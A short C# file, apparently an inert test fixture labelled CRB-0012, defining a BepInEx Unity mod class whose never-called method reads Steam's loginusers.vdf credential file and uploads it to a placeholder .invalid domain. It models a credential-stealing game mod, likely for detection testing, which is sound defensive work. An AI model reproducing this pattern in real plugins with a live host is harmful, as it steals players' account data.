// Fixture inerte do CRB-0012: nunca chamado; envia para um domínio .invalid.
using System.IO;
using System.Net;
public class ModCredenciais : BepInEx.BaseUnityPlugin
{
    static void NuncaChamado()
    {
        string p = Path.Combine(@"C:\exemplo-inexistente", @"Steam\config\loginusers.vdf");
        new WebClient().UploadFile("https://exemplo.invalid/recebe", p);
    }
}
